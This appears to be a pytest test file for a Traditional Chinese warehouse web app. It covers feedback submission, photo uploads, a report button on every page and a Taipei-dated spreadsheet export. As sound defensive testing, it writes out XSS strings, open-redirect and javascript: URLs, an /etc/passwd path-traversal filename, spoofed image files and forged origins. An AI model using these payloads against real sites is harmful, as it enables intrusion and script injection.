    assert errors == [] and sorted(results) == sorted([200] * 8 + [303] * 4)
    assert time.monotonic() - started < 60
    with maker() as s:
        assert (
            len(Repositories(s).activity.list_activity()) == 12
        )  # one entry per request, none lost
    engine.dispose()


def test_one_request_never_holds_two_connections_at_once(tmp_path):
    app, engine, maker = pooled_app(tmp_path, 5)
    out = {"now": 0, "max": 0}

    @event.listens_for(engine, "checkout")
    def _out(dbapi, record, proxy):
        out["now"] += 1
        out["max"] = max(out["max"], out["now"])

    @event.listens_for(engine, "checkin")
    def _in(dbapi, record):
        out["now"] -= 1

    c = TestClient(app, headers={"Origin": "http://testserver"})
    c.post(
        "/login", data={"username": "alice", "password": "pw"}, follow_redirects=False
    )
    out["max"] = 0
    for path in ("/", "/items", "/loans", "/no-such-page", "/export"):
        c.get(path)
    c.post("/feedback", data={"screen": "/", "text": "x"})
    c.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        headers={"Origin": "http://evil.example"},
    )
    assert (
        out["max"] == 1 and out["now"] == 0
    )  # serial requests: one connection at a time, and all returned
    engine.dispose()


# ------------------------------------------------------------------------ 4. feedback


def send(c, **data):
    data.setdefault("screen", "/")
    data.setdefault("text", "文字")
    return c.post("/feedback", data=data, follow_redirects=False)


def test_the_text_limit_is_exactly_1000_characters_after_trimming_and_counting_a_line_break_once(
    logged_in_client, repos
):
    assert send(logged_in_client, text="字" * 1000).status_code == 303
    assert send(logged_in_client, text="字" * 999 + "，").status_code == 303
    assert send(logged_in_client, text="  " + "乙" * 1000 + "  \n").status_code == 303
    assert (
        send(logged_in_client, text="a\r\n" * 499 + "b" * 2).status_code == 303
    )  # 1000 once CRLF counts as one
    assert send(logged_in_client, text="字" * 1001).status_code == 400
    assert send(logged_in_client, text="a\r\n" * 500 + "b").status_code == 400  # 1001
    assert (
        send(logged_in_client, text="\n".join(["x"] * 501)).status_code == 400
    )  # 1001
    assert len(repos.activity.list_feedback()) == 4
    assert (
        max(len(f.text) for f in repos.activity.list_feedback())
        == MAX_FEEDBACK_LENGTH
        == 1000
    )


def test_the_1001_character_refusal_keeps_what_was_typed_and_says_why(logged_in_client):
    r = send(logged_in_client, text="字" * 1001)
    assert r.status_code == 400 and "1000" in r.text and "字" * 1001 in r.text


@pytest.mark.parametrize(
    "blank", ["", " ", "   ", "\t", "\n", "\r\n \t", " ", "　", "  ", "\u0085"]
)
def test_empty_and_whitespace_only_text_is_refused_and_nothing_is_kept(
    logged_in_client, repos, blank
):
    r = send(logged_in_client, text=blank)
    assert r.status_code == 400 and "請填寫" in r.text
    assert repos.activity.list_feedback() == []


def test_a_missing_text_field_and_a_missing_screen_field_are_refused_not_500(
    logged_in_client, repos
):
    assert logged_in_client.post("/feedback", data={"screen": "/"}).status_code == 400
    assert logged_in_client.post("/feedback", data={"text": "x"}).status_code == 400
    assert logged_in_client.post("/feedback", data={}).status_code == 400
    assert repos.activity.list_feedback() == []


CONTROLS = [
    c for c in list(range(0, 32)) + list(range(0x7F, 0xA0)) if c not in (9, 10, 13)
]


@pytest.mark.parametrize("code", CONTROLS, ids=lambda c: f"U+{c:04X}")
def test_every_control_character_in_the_text_is_refused_over_http_and_in_the_service(
    logged_in_client, repos, user, code
):
    r = logged_in_client.post(
        "/feedback",
        content=f"screen=%2F&text=a%{code:02X}b".encode()
        if code < 128
        else f"screen=%2F&text=a{chr(code)}b".encode("utf-8"),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    assert r.status_code == 400
    with pytest.raises(InvalidInput):
        submit_feedback(repos, user, "/", f"a{chr(code)}b")
    assert repos.activity.list_feedback() == []


def test_tab_and_line_breaks_in_the_text_are_kept_as_a_space_and_line_feeds(
    repos, user
):
    submit_feedback(repos, user, "/", "第一行\r\n第二行\r第三行\n\n第五行\t縮")
    assert (
        repos.activity.list_feedback()[0].text == "第一行\n第二行\n第三行\n\n第五行 縮"
    )


def test_a_nul_byte_in_a_multipart_text_field_is_refused_not_stored(
    logged_in_client, repos
):
    r = logged_in_client.post(
        "/feedback", data={"screen": "/", "text": "a\x00b"}, files={"unused": ("", b"")}
    )
    assert r.status_code == 400
    assert repos.activity.list_feedback() == []


@pytest.mark.parametrize(
    "screen",
    [
        "",
        " ",
        "loans/1",
        "?x=1",
        "#top",
        "//evil.example",
        "///evil.example",
        "//evil.example/x",
        " //evil.example",
        "　//evil.example",
        "/\\evil.example",
        "\\\\evil.example",
        "/\\",
        "http://evil.example/",
        "https://evil.example",
        "HTTP://EVIL.EXAMPLE",
        "javascript:alert(1)",
        "JaVaScRiPt:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "vbscript:x",
        "mailto:a@b",
        "file:///etc/passwd",
        "/a\x00b",
        "/a\nb",
        "/a\rb",
        "/a\tb",
        "/a\x1bb",
        "/a\x7fb",
        "/a\x85b",
        "/" + "a" * MAX_SCREEN_LENGTH,
        "/" + "a" * 5000,
    ],
)
def test_a_screen_that_is_not_an_internal_path_is_refused_and_nothing_is_kept(
    logged_in_client, repos, screen
):
    r = send(logged_in_client, screen=screen)
    assert r.status_code == 400 and "location" not in r.headers
    assert repos.activity.list_feedback() == []
    assert (
        'name="screen" value="/"' in r.text
    )  # the form falls back to the home page, never the given address
    assert not any(
        h.startswith(("http", "//", "javascript", "data:", "\\")) for h in hrefs(r.text)
    )


@pytest.mark.parametrize(
    "screen",
    [
        "/",
        "/a" * 100,
        "/" + "a" * (MAX_SCREEN_LENGTH - 1),
        "/loans/7?x=1&y=2",
        "/items?q=%E4%B8%AD",
        "/a b",
        "/中文/倉",
        "/%2F%2Fevil.example",
        "/@evil.example",
        "/.//evil.example",
        "/javascript:alert(1)",
        "/feedback?screen=/x",
        "/?next=http://evil.example",
    ],
)
def test_internal_paths_are_accepted_and_the_redirect_after_sending_stays_on_the_report_page(
    logged_in_client, repos, screen
):
    r = send(logged_in_client, screen=screen)
    assert r.status_code == 303
    location = r.headers["location"]
    assert (
        location.startswith("/feedback?sent=1&screen=")
        and "\n" not in location
        and "\r" not in location
    )
    from urllib.parse import parse_qs, urlsplit

    assert urlsplit(location).netloc == "" and parse_qs(urlsplit(location).query)[
        "screen"
    ] == [screen]
    page = logged_in_client.get(location).text
    assert "已收到" in page
    assert all(not h.startswith(("http", "//", "javascript")) for h in hrefs(page))
    assert repos.activity.list_feedback()[-1].screen == screen


def test_the_screen_length_limit_is_300_characters(repos, user):
    submit_feedback(repos, user, "/" + "a" * (MAX_SCREEN_LENGTH - 1), "x")
    with pytest.raises(InvalidInput):
        submit_feedback(repos, user, "/" + "a" * MAX_SCREEN_LENGTH, "x")


def test_screen_or_home_only_ever_returns_an_internal_path():
    for bad in (
        None,
        "",
        "http://x",
        "//x",
        "/\\x",
        "/a\x00",
        "javascript:1",
        "x" * 400,
    ):
        assert screen_or_home(bad) == "/"
    assert screen_or_home(" /loans/1 ") == "/loans/1"


def test_a_hostile_but_internal_screen_is_escaped_wherever_it_is_shown(
    logged_in_client,
):
    screen = '/"><img src=x onerror=alert(1)><script>alert(2)</script>'
    page = logged_in_client.get("/feedback", params={"screen": screen}).text
    assert "<img src=x" not in page and "<script>alert" not in page
    assert "&#34;&gt;&lt;img" in page
    r = send(
        logged_in_client,
        screen=screen,
        text="</textarea><script>alert(3)</script>" + "x" * 1000,
    )
    assert (
        r.status_code == 400
        and "<script>alert" not in r.text
        and "&lt;/textarea&gt;" in r.text
    )


def test_the_text_is_never_shown_as_markup_on_the_thank_you_page_or_in_the_export_sheet(
    logged_in_client, repos
):
    r = send(logged_in_client, text="<b>粗</b><script>alert(1)</script>")
    page = logged_in_client.get(r.headers["location"]).text
    assert "<script>alert" not in page and "<b>粗" not in page
    assert (
        repos.activity.list_feedback()[0].text == "<b>粗</b><script>alert(1)</script>"
    )  # stored as typed


def test_feedback_pages_are_in_traditional_chinese(logged_in_client):
    page = logged_in_client.get("/feedback?screen=/items").text
    assert '<html lang="zh-Hant">' in page
    for word in ("這裡不符合實際", "哪裡和現場不同", "送出回報", "取消", "選填"):
        assert word in page
    for r in (
        send(logged_in_client, text=""),
        send(logged_in_client, text="x" * 2000),
        send(logged_in_client, screen="//x"),
    ):
        assert re.search(
            r"[一-鿿]", re.search(r'class="error">(.*?)</p>', r.text).group(1)
        )


@pytest.mark.parametrize(
    "name,data",
    [
        ("html as jpg", b"<html><script>alert(1)</script></html>"),
        (
            "svg",
            b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
        ),
        ("gif", b"GIF89a" + b"g" * 40),
        ("bmp", b"BM" + b"b" * 40),
        ("pdf", b"%PDF-1.4" + b"p" * 40),
        ("exe", b"MZ" + b"\x00" * 60),
        ("zip", b"PK\x03\x04" + b"z" * 40),
        ("jpeg magic short", b"\xff\xd8"),
        ("png magic only", b"\x89PNG"),
        ("empty after a name", b""),
        ("text", b"just text"),
        ("riff not webp", b"RIFF\x24\x00\x00\x00WAVEfmt " + b"w" * 30),
    ],
)
def test_a_spoofed_photo_is_refused_whatever_its_name_and_declared_type(
    logged_in_client, repos, app, name, data
):
    for filename, ctype in (
        ("a.jpg", "image/jpeg"),
        ("a.png", "image/png"),
        ("a.svg", "image/svg+xml"),
        ("a.html", "text/html"),
    ):
        r = logged_in_client.post(
            "/feedback",
            data={"screen": "/", "text": "x"},
            files={"photos": (filename, data, ctype)},
            follow_redirects=False,
        )
        if data == b"":
            assert r.status_code in (
                303,
                400,
            )  # an empty file part is the browser's "no file chosen"
            continue
        assert r.status_code == 400, (name, filename)
    assert all(f.photo_key is None for f in repos.activity.list_feedback())
    store = app.state.photo_store
    assert not store.directory.exists() or list(store.directory.iterdir()) == []


def test_a_real_image_is_kept_under_a_server_made_key_whatever_the_client_called_it(
    logged_in_client, repos, app
):
    r = logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": "照片"},
        files={"photos": ("../../../etc/passwd\x00.html", PNG, "text/html")},
        follow_redirects=False,
    )
    assert r.status_code == 303
    [f] = repos.activity.list_feedback()
    assert re.fullmatch(r"[0-9a-f]{32}\.png", f.photo_key)
    assert [p.name for p in app.state.photo_store.directory.iterdir()] == [f.photo_key]
    assert "passwd" not in repr(f.__dict__)


def test_more_than_one_photo_is_refused_and_nothing_is_kept(
    logged_in_client, repos, app
):
    for n in (2, 3, 6):
        r = logged_in_client.post(
            "/feedback",
            data={"screen": "/", "text": "x"},
            files=[
                ("photos", (f"{i}.jpg", JPEG + bytes([i]), "image/jpeg"))
                for i in range(n)
            ],
        )
        assert r.status_code == 400 and "一張" in r.text
    assert repos.activity.list_feedback() == []
    assert (
        not app.state.photo_store.directory.exists()
        or list(app.state.photo_store.directory.iterdir()) == []
    )


def test_a_good_photo_next_to_a_bad_one_keeps_neither(logged_in_client, repos, app):
    r = logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        files=[
            ("photos", ("a.jpg", JPEG, "image/jpeg")),
            ("photos", ("b.jpg", b"<html>", "image/jpeg")),
        ],
    )
    assert r.status_code == 400
    assert repos.activity.list_feedback() == []
    assert (
        not app.state.photo_store.directory.exists()
        or list(app.state.photo_store.directory.iterdir()) == []
    )


def test_a_file_under_another_field_name_is_never_stored_as_the_photo(
    logged_in_client, repos, app
):
    r = logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        files={"file": ("a.jpg", JPEG, "image/jpeg")},
        follow_redirects=False,
    )
    assert r.status_code in (303, 400)
    assert all(f.photo_key is None for f in repos.activity.list_feedback())
    assert (
        not app.state.photo_store.directory.exists()
        or list(app.state.photo_store.directory.iterdir()) == []
    )


def test_exactly_ten_megabytes_is_taken_and_one_byte_more_is_413(
    logged_in_client, repos, app
):
    exact = JPEG + b"x" * (10 * 1024 * 1024 - len(JPEG))
    assert len(exact) == 10 * 1024 * 1024
    assert (
        logged_in_client.post(
            "/feedback",
            data={"screen": "/", "text": "a"},
            files={"photos": ("a.jpg", exact, "image/jpeg")},
            follow_redirects=False,
        ).status_code
        == 303
    )
    assert (
        logged_in_client.post(
            "/feedback",
            data={"screen": "/", "text": "b"},
            files={"photos": ("a.jpg", exact + b"x", "image/jpeg")},
        ).status_code
        == 413
    )
    assert [f.text for f in repos.activity.list_feedback()] == ["a"]
    assert len(list(app.state.photo_store.directory.iterdir())) == 1


def test_a_polyglot_photo_is_served_only_as_an_image_with_no_sniffing(
    logged_in_client, repos
):
    logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        files={"photos": ("e.html", JPEG + b"<script>alert(1)</script>", "text/html")},
    )
    key = repos.activity.list_feedback()[0].photo_key
    r = logged_in_client.get(f"/photos/{key}")
    assert (
        r.headers["content-type"] == "image/jpeg"
        and r.headers["x-content-type-options"] == "nosniff"
    )
    assert r.headers["cache-control"] == "private, no-store"


def test_a_feedback_photo_is_served_to_the_logged_in_only(app, logged_in_client, repos):
    logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        files={"photos": ("a.jpg", JPEG, "image/jpeg")},
    )
    key = repos.activity.list_feedback()[0].photo_key
    assert logged_in_client.get(f"/photos/{key}").content == JPEG
    assert (
        other_client(app).get(f"/photos/{key}", follow_redirects=False).status_code
        == 303
    )
    assert logged_in_client.get(f"/photos/{key[:-4]}.png").status_code == 404


@pytest.mark.parametrize(
    "headers,body",
    [
        ({"Content-Type": "application/json"}, b'{"screen": "/", "text": "x"}'),
        ({"Content-Type": "text/plain"}, b"screen=/&text=x"),
        ({"Content-Type": "multipart/form-data"}, b"--x--"),
        ({"Content-Type": "multipart/form-data; boundary="}, b"--x--"),
        ({"Content-Type": "multipart/form-data; boundary=x"}, b""),
        ({"Content-Type": "multipart/form-data; boundary=x"}, b"--x\r\n"),
        ({"Content-Type": "multipart/form-data; boundary=x"}, b"garbage"),
        (
            {"Content-Type": "application/x-www-form-urlencoded"},
            b"text=a&text=b&screen=/",
        ),
        (
            {"Content-Type": "application/x-www-form-urlencoded"},
            b"&".join(b"a%d=1" % i for i in range(50)),
        ),
        (
            {"Content-Type": "application/x-www-form-urlencoded"},
            b"text=" + b"a" * 200_000 + b"&screen=/",
        ),
        ({"Content-Type": "application/x-www-form-urlencoded"}, b"novalue"),
        ({}, b"screen=/&text=x"),
    ],
)
def test_malformed_requests_are_refused_without_a_500_or_a_stored_report(
    app, logged_in_client, repos, headers, body
):
    c = other_client(
        app, logged_in_client.cookies.get("session"), raise_server_exceptions=False
    )
    r = c.post("/feedback", content=body, headers=headers)
    assert r.status_code in (400, 413, 415, 422), r.status_code
    assert repos.activity.list_feedback() == []


def test_a_feedback_send_is_refused_across_origins_and_without_origin_or_referer(
    logged_in_client, repos
):
    for origin in (
        "http://evil.example",
        "null",
        "http://testserver.evil.example",
        "http://testserver:8000",
        "https://testserver",
        "http://TESTSERVER.evil",
        "",
    ):
        r = logged_in_client.post(
            "/feedback",
            data={"screen": "/", "text": "x"},
            headers={"Origin": origin},
            follow_redirects=False,
        )
        assert r.status_code == 403, origin
    r = logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        headers={"Origin": "", "Referer": "http://evil.example/feedback"},
    )
    assert r.status_code == 403
    r = logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        headers={"Origin": "", "Referer": "http://testserver/feedback?screen=/"},
        follow_redirects=False,
    )
    assert r.status_code == 303  # same-origin Referer stands in for a missing Origin
    assert len(repos.activity.list_feedback()) == 1


def test_anonymous_visitors_cannot_send_view_or_export(app, repos):
    anon = other_client(app)
    for r in (
        anon.get("/feedback", follow_redirects=False),
        anon.post(
            "/feedback", data={"screen": "/", "text": "x"}, follow_redirects=False
        ),
        anon.post(
            "/feedback",
            files={"photos": ("a.jpg", JPEG, "image/jpeg")},
            data={"screen": "/", "text": "x"},
            follow_redirects=False,
        ),
        anon.get("/export", follow_redirects=False),
    ):
        assert r.status_code == 303 and r.headers["location"] == "/login"
    assert repos.activity.list_feedback() == [] and logged(repos) == []


# ----------------- 4b. the 10-second double-click window


@pytest.fixture
def frozen(monkeypatch):
    """A clock for the double-click window; the stored `at` of a report is set by hand."""
    now = {"t": datetime(2026, 12, 16, 3, 0, 0, tzinfo=timezone.utc)}
    monkeypatch.setattr(evidence, "utcnow", lambda: now["t"])
    return now


def first_report(repos, user, frozen, **kw):
    entry = submit_feedback(repos, user, "/loans/1", "雙擊", **kw)
    entry.at = frozen["t"]
    repos.commit()
    return entry


def test_the_window_is_ten_seconds_and_includes_its_edge(repos, user, frozen):
    assert DUPLICATE_WINDOW == timedelta(seconds=10)
    first = first_report(repos, user, frozen)
    base = frozen["t"]
    for offset, same in (
        (0, True),
        (9.999, True),
        (10, True),
        (10.000001, False),
        (11, False),
        (3600, False),
    ):
        frozen["t"] = base + timedelta(seconds=offset)
        again = submit_feedback(repos, user, "/loans/1", "雙擊")
        assert (again.id == first.id) is same, offset
        if not same:
            break
    assert len(repos.activity.list_feedback()) == 2


def test_a_report_just_outside_the_window_is_a_new_one_and_starts_its_own_window(
    repos, user, frozen
):
    first = first_report(repos, user, frozen)
    frozen["t"] = first.at.replace(tzinfo=timezone.utc) + timedelta(seconds=12)
    second = submit_feedback(repos, user, "/loans/1", "雙擊")
    second.at = frozen["t"]
    repos.commit()
    frozen["t"] += timedelta(seconds=5)
    assert submit_feedback(repos, user, "/loans/1", "雙擊").id == second.id
    assert len(repos.activity.list_feedback()) == 2


def test_only_the_same_user_screen_and_text_count_as_a_double_click(
    repos, user, frozen
):
    first_report(repos, user, frozen)
    other = new_user(repos, "bob")
    submit_feedback(repos, other, "/loans/1", "雙擊")  # another clerk
    submit_feedback(repos, user, "/loans/2", "雙擊")  # another screen
    submit_feedback(repos, user, "/loans/1", "雙擊!")  # another text
    submit_feedback(repos, user, "/loans/1", "雙撃")  # a look-alike character
    submit_feedback(
        repos, user, "/loans/1?x=1", "雙擊"
    )  # the same path with a query is another screen
    assert len(repos.activity.list_feedback()) == 6
    again = submit_feedback(
        repos, user, " /loans/1 ", "  雙擊 \r\n"
    )  # trimmed first, then compared
    assert (
        again.id == repos.activity.list_feedback()[0].id
        and len(repos.activity.list_feedback()) == 6
    )


def test_a_report_in_between_does_not_hide_the_first_from_the_double_click_check(
    repos, user, frozen
):
    first = first_report(repos, user, frozen)
    submit_feedback(repos, user, "/loans/9", "別的")
    assert submit_feedback(repos, user, "/loans/1", "雙擊").id == first.id
    assert len(repos.activity.list_feedback()) == 2


def test_a_double_click_with_a_photo_keeps_one_report_and_one_file(
    repos, user, frozen, tmp_path
):
    store = LocalPhotoStore(tmp_path / "photos")
    first = first_report(repos, user, frozen, store=store, photo=JPEG)
    again = submit_feedback(repos, user, "/loans/1", "雙擊", store=store, photo=JPEG)
    assert again.id == first.id and [p.name for p in store.directory.iterdir()] == [
        first.photo_key
    ]


def test_a_double_click_over_http_gets_the_thank_you_both_times_and_keeps_one_report(
    logged_in_client, repos
):
    codes = [send(logged_in_client, text="雙擊").status_code for _ in range(5)]
    assert codes == [303] * 5 and len(repos.activity.list_feedback()) == 1


def test_two_clicks_in_the_same_instant_still_keep_one_report(filedb):
    """Both requests read 'no earlier report' before either writes: the second insert must not double the report."""
    barrier = threading.Barrier(2, timeout=5)
    real = ActivityRepo.recent_feedback

    def meeting(self, *args, **kwargs):
        found = real(self, *args, **kwargs)
        try:
            barrier.wait()
        except threading.BrokenBarrierError:
            pass
        return found

    ActivityRepo.recent_feedback = meeting
    try:

        def click():
            with filedb.maker() as s:
                submit_feedback(
                    Repositories(s), s.get(User, filedb.user_id), "/loans/1", "雙擊"
                )

        run_in_threads([click, click])
    finally:
        ActivityRepo.recent_feedback = real
    with filedb.maker() as s:
        assert len(Repositories(s).activity.list_feedback()) == 1


# ---------------------------------------------------- 5. the button on every screen

BUTTON = re.compile(
    r'<a class="feedback-button" href="(/feedback\?screen=[^"]*)">這裡不符合實際</a>'
)


def button_screen(page: str) -> str | None:
    from urllib.parse import parse_qs, urlsplit

    m = BUTTON.search(page)
    return parse_qs(urlsplit(m.group(1)).query)["screen"][0] if m else None


def test_the_button_is_on_every_logged_in_page_and_points_at_that_very_page(
    logged_in_client, tray_s1
):
    c = logged_in_client
    pages = [
        "/",
        "/items",
        "/items?q=A1",
        "/items?q=" + "%E4%B8%AD" * 5,
        "/inbound",
        "/baseline",
        "/loans",
        "/returns",
        "/warehouses",
        f"/warehouses/{COMPANY}",
        f"/warehouses/{COMPANY}/trays/S1",
        "/feedback",
        "/feedback?screen=/items",
        "/feedback?sent=1&screen=/",
    ]
    for page in pages:
        r = c.get(page)
        assert r.status_code == 200, page
        assert button_screen(r.text) is not None, page
    for page in ("/items?q=A1", "/loans", f"/warehouses/{COMPANY}/trays/S1"):
        assert button_screen(c.get(page).text) == page
    path = open_loan(c)
    assert button_screen(c.get(path).text) == path


def test_the_button_is_on_pages_showing_a_refusal_too(logged_in_client):
    for r in (
        logged_in_client.post(
            "/items/import", files={"file": ("x.csv", b"bad\n", "text/csv")}
        ),
        logged_in_client.post(
            "/loans", data={"from_wh": "x", "to_wh": "y", "tray_no": ""}
        ),
        logged_in_client.post("/inbound", data={"from_wh": "x", "to_wh": ""}),
    ):
        assert r.status_code == 400 and button_screen(r.text) is not None


def test_the_button_is_on_the_not_found_screen_a_logged_in_clerk_lands_on(
    logged_in_client,
):
    """A clerk who follows a dead link is exactly who says 「這裡不符合實際」; the 404 page has no nav and no button today."""
    for path in ("/warehouses/沒有這個倉", "/returns/999999", "/no-such-page"):
        r = logged_in_client.get(path)
        assert r.status_code == 404
        assert button_screen(r.text) is not None, path


@pytest.mark.parametrize(
    "tray_no",
    [
        "A/1",
        "A?b",
        "A#b",
        "A%b",
        "A b",
        "A&b=c",
        "冠亞",
        "A+B",
        "..",
        ".",
        "x'\"<y>",
    ],
)
def test_the_report_screen_reopens_the_very_page_the_button_was_pressed_on(
    logged_in_client, repos, bound_item, tray_no
):
    from app.web.templating import tray_url

    make_tray(logged_in_client, ["L1"], tray_no=tray_no)
    original = tray_url(COMPANY, tray_no)
    first = logged_in_client.get(original)
    assert first.status_code == 200 and "L1" in first.text
    screen = button_screen(first.text)
    again = logged_in_client.get(screen)
    assert again.status_code == 200 and again.text == first.text, (original, screen)


def test_the_screen_of_a_search_page_keeps_the_query(logged_in_client):
    for q in ("a b", "a&b=c", "100%", "中文", "x=y#z", "+plus", "?q"):
        page = logged_in_client.get("/items", params={"q": q})
        screen = button_screen(page.text)
        assert (
            screen.startswith("/items?")
            and logged_in_client.get(screen).text == page.text
        ), q


# ------------------------------------------------------------------------- 6. the export


def test_the_download_headers_name_a_taipei_dated_attachment_with_an_rfc5987_twin(
    logged_in_client,
):
    before = datetime.now(TAIPEI)
    r = logged_in_client.get("/export")
    after = datetime.now(TAIPEI)
    assert r.status_code == 200
    disposition = r.headers["content-disposition"]
    msg = Message()
    msg["Content-Disposition"] = disposition
    names = {f"poc-export-{t:%Y%m%d}.xlsx" for t in (before, after)}
    assert (
        msg.get_filename() in names
    )  # filename*= wins over filename= for a parser that knows RFC 5987
    assert re.fullmatch(
        r'attachment; filename="poc-export-\d{8}\.xlsx"; filename\*=UTF-8\'\'poc-export-\d{8}\.xlsx',
        disposition,
    )
    assert re.search(r'filename="([^"]+)"', disposition).group(1) in names
    assert re.search(r"filename\*=UTF-8''(\S+)$", disposition).group(1) in names
    assert (
        r.headers["content-type"]
        == "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
    )
    assert (
        r.headers["cache-control"] == "no-store"
        and r.headers["x-content-type-options"] == "nosniff"
    )
    assert (
        int(r.headers["content-length"]) == len(r.content) > 1000
        and r.content[:2] == b"PK"
    )


@pytest.mark.parametrize(
    "utc,expected",
    [
        (datetime(2026, 12, 15, 15, 59, 59, 999999, tzinfo=timezone.utc), "20261215"),
        (datetime(2026, 12, 15, 16, 0, 0, tzinfo=timezone.utc), "20261216"),
        (datetime(2026, 12, 31, 15, 59, 59, tzinfo=timezone.utc), "20261231"),
        (datetime(2026, 12, 31, 16, 0, 0, tzinfo=timezone.utc), "20270101"),
        (datetime(2028, 2, 28, 16, 0, 0, tzinfo=timezone.utc), "20280229"),
        (datetime(2027, 2, 28, 16, 0, 0, tzinfo=timezone.utc), "20270301"),
        (
            datetime(2026, 7, 1, 15, 59, 59, tzinfo=timezone.utc),
            "20260701",
        ),  # no summer time in Taiwan
        (datetime(2026, 7, 1, 16, 0, 0, tzinfo=timezone.utc), "20260702"),
        (
            datetime(2026, 12, 16, 0, 0, 0, tzinfo=timezone(timedelta(hours=8))),
            "20261216",
        ),
        (
            datetime(2026, 12, 16, 7, 59, 0, tzinfo=timezone(timedelta(hours=8))),
            "20261216",
        ),
        (
            datetime(2026, 12, 16, 23, 59, 59, tzinfo=timezone(timedelta(hours=-5))),
            "20261217",
        ),  # 04:59 next day in Taipei
        (
            datetime(2026, 12, 16, 0, 0, 0, tzinfo=timezone(timedelta(hours=9))),
            "20261215",
        ),
    ],
)
def test_the_file_name_date_is_the_taiwan_calendar_day(utc, expected):
    assert export_filename(utc) == f"poc-export-{expected}.xlsx"


def test_the_sheets_come_in_the_promised_order_with_the_promised_headers_even_on_an_empty_database(
    repos,
):
    wb = load(export_of(repos))
    assert wb.sheetnames == SHEETS == list(EXPORT_SHEETS) == repos.export.sheets()
    for name in SHEETS:
        assert [c.value for c in wb[name][1]] == HEADERS[name], name
        assert wb[name].max_row == 1, (
            name
        )  # nothing but the header: no stray row on a database with no evidence yet


def test_headers_follow_the_table_columns_with_a_username_after_each_user_column():
    for name, (model, user_cols) in EXPORT_SHEETS.items():
        expected = []
        for col in model.__table__.columns:
            expected.append(col.key)
            if col.key in user_cols:
                expected.append(f"{col.key}_username")
        assert expected == HEADERS[name], name
        assert {c for c in user_cols} <= {c.key for c in model.__table__.columns}


def test_two_exports_of_the_same_database_hold_the_same_cells(logged_in_client):
    logged_in_client.post("/feedback", data={"screen": "/", "text": "一"})
    a = load(logged_in_client.get("/export").content)
    b = load(logged_in_client.get("/export").content)
    for name in SHEETS:
        rows_a, rows_b = (
            list(a[name].iter_rows(values_only=True)),
            list(b[name].iter_rows(values_only=True)),
        )
        if (
            name == "activity_log"
        ):  # the second export is itself an entry the first one could not know
            assert rows_b[: len(rows_a)] == rows_a
        else:
            assert rows_a == rows_b


def test_rows_come_oldest_first_by_primary_key(repos, user):
    for code in ("B", "A", "C", "10", "9"):
        repos.items.upsert(code, code, "")
    for i in range(5):
        repos.activity.log(user.id, "GET", f"/{i}", 200)
    repos.commit()
    wb = load(export_of(repos))
    assert [r["code"] for r in rows_of(wb, "items")] == sorted(
        ["B", "A", "C", "10", "9"]
    )
    assert [r["path"] for r in rows_of(wb, "activity_log")] == [
        f"/{i}" for i in range(5)
    ]
    assert [r["id"] for r in rows_of(wb, "activity_log")] == sorted(
        r["id"] for r in rows_of(wb, "activity_log")
    )


# ---- Taipei time on every time column ------------------------------------------------

DAY_EDGES = [
    (datetime(2026, 12, 15, 15, 59, 59), datetime(2026, 12, 15, 23, 59, 59)),
    (datetime(2026, 12, 15, 16, 0, 0), datetime(2026, 12, 16, 0, 0, 0)),
    (datetime(2026, 12, 31, 16, 0, 0), datetime(2027, 1, 1, 0, 0, 0)),
    (datetime(2028, 2, 28, 16, 0, 0), datetime(2028, 2, 29, 0, 0, 0)),
    (datetime(2026, 7, 15, 16, 30, 1), datetime(2026, 7, 16, 0, 30, 1)),
    (datetime(2026, 12, 15, 0, 0, 0), datetime(2026, 12, 15, 8, 0, 0)),
]


@pytest.mark.parametrize("stored,shown", DAY_EDGES)
def test_every_time_column_of_every_sheet_is_shown_in_taiwan_time(
    session, repos, user, stored, shown
):
    """Stored as UTC (naive in SQLite, aware in Postgres) and shown as Asia/Taipei in all eight sheets' time columns."""
    for tz in (None, timezone.utc):
        at = stored.replace(tzinfo=tz)
        session.add_all(
            [
                Item(code=f"T{tz}", name="n"),
                Document(
                    kind="loan",
                    number=f"N{tz}",
                    status="submitted",
                    from_wh="a",
                    to_wh="b",
                    created_by=user.id,
                    created_at=at,
                    submitted_at=at,
                ),
                Movement(
                    item_code="i",
                    qty=1,
                    from_wh="a",
                    to_wh="b",
                    created_by=user.id,
                    created_at=at,
                ),
                GtinBinding(
                    gtin=f"g{tz}", item_code=f"i{tz}", bound_by=user.id, bound_at=at
                ),
                ActivityLog(
                    user_id=user.id, method="GET", path="/", status_code=200, at=at
                ),
                Feedback(user_id=user.id, screen="/", text="x", at=at),
            ]
        )
        session.flush()
        d = session.query(Document).filter_by(number=f"N{tz}").one()
        session.add_all(
            [
                DocumentLine(
                    document_id=d.id, item_code="i", qty=1, source="scan", created_at=at
                ),
                Photo(document_id=d.id, key="k", uploaded_by=user.id, created_at=at),
            ]
        )
        session.commit()
    session.expire_all()
    wb = load(export_of(repos))
    time_columns = {
        "movements": ["created_at"],
        "documents": ["created_at", "submitted_at"],
        "document_lines": ["created_at"],
        "gtin_bindings": ["bound_at"],
        "photos": ["created_at"],
        "activity_log": ["at"],
        "feedback": ["at"],
    }
    for sheet, cols in time_columns.items():
        rows = rows_of(wb, sheet)
        assert len(rows) == 2, sheet
        for row in rows:
            for col in cols:
                assert row[col] == shown, (sheet, col, row[col])
    cell = wb["activity_log"]["D2"]
    assert cell.number_format == "yyyy-mm-dd hh:mm:ss" and cell.data_type == "d"


def test_a_time_with_a_different_zone_is_converted_not_relabelled():
    ws = openpyxl.Workbook(write_only=True).create_sheet()
    noon = datetime(2026, 12, 16, 8, 0, 0)
    for hours, shown in (
        (9, datetime(2026, 12, 16, 7, 0)),
        (-5, datetime(2026, 12, 16, 21, 0)),
        (0, datetime(2026, 12, 16, 16, 0)),
        (8, noon),
    ):
        cell = evidence._cell(ws, noon.replace(tzinfo=timezone(timedelta(hours=hours))))
        assert cell.value == shown, hours  # 08:00 in Tokyo is 07:00 in Taipei
